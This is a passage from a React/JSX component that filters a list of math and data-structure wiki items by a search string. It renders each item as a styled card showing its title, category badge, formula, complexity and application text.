                    <Search className="w-3.5 h-3.5 text-slate-500 absolute left-2.5 top-2.5 animate-pulse" />
                  </div>
                </div>

                {/* List of matched items */}
                <div className="space-y-3.5 pt-1.5 max-h-[440px] overflow-y-auto pr-1 scrollbar-thin scrollbar-thumb-slate-900">
                  {MATH_WIKI_ITEMS.filter((item) => {
                    return (
                      item.title.toLowerCase().includes(mathWikiSearch.toLowerCase()) ||
                      item.conceptName.toLowerCase().includes(mathWikiSearch.toLowerCase()) ||
                      item.description.toLowerCase().includes(mathWikiSearch.toLowerCase()) ||
                      (item.formula && item.formula.toLowerCase().includes(mathWikiSearch.toLowerCase()))
                    );
                  }).map((item, index) => (
                    <div
                      key={index}
                      className="group border border-slate-850/60 leading-relaxed bg-slate-905/30 hover:bg-slate-900/40 p-4 rounded-2xl transition-all duration-300 space-y-3 flex flex-col justify-between shadow-md"
                    >
                      <div className="flex items-start justify-between">
                        <div>
                          <h4 className="text-xs font-bold text-slate-100 group-hover:text-violet-400 transition-colors flex items-center gap-1.5 leading-snug">
                            <BookOpen className="w-3.5 h-3.5 text-violet-400 shrink-0" />
                            {item.title}
                          </h4>
                          <span className="text-[9px] font-mono text-slate-500 mt-0.5 block font-semibold">{item.conceptName}</span>
                        </div>
                        <span className={`text-[8.5px] font-mono font-bold tracking-widest px-2 py-0.5 rounded-md border capitalize ${
                          item.category === "data_logarithms"
                            ? "bg-violet-950/20 border-violet-500/20 text-violet-400"
                            : item.category === "datascience"
                            ? "bg-pink-955/20 border-pink-500/20 text-pink-400"
                            : item.category === "datastructures"
                            ? "bg-emerald-950/20 border-emerald-500/20 text-emerald-400"
                            : "bg-blue-950/20 border-blue-500/20 text-blue-400"
                        }`}>
                          {item.category.replace("_", " ")}
                        </span>
                      </div>

                      {item.formula && (
                        <div className="bg-slate-950/90 border border-slate-900 p-2.5 rounded-lg leading-none font-mono text-[10px] text-violet-400 flex items-center justify-between">
                          <span>{item.formula}</span>
                          {item.complexity && (
                            <span className="text-[8.5px] font-sans font-bold text-emerald-400">{item.complexity}</span>
                          )}
                        </div>
                      )}

                      <p className="text-[11px] text-slate-400 leading-relaxed">
                        {item.description}
                      </p>

                      <div className="grid grid-cols-1 pt-2 border-t border-slate-900 text-[10px] leading-relaxed">
                        <div className="space-y-1">
                          <span className="text-[9px] font-bold text-violet-400 uppercase font-mono tracking-wider block bg-violet-950/10 w-max px-1.5 py-0.2 rounded">
                            Application & Systems Deployment
                          </span>
                          <p className="text-slate-450">{item.application}</p>
                        </div>
                      </div>
                    </div>
                  ))}
                </div>
              </div>
            )}
          </div>
        )}
      </div>
    </div>
  );
}
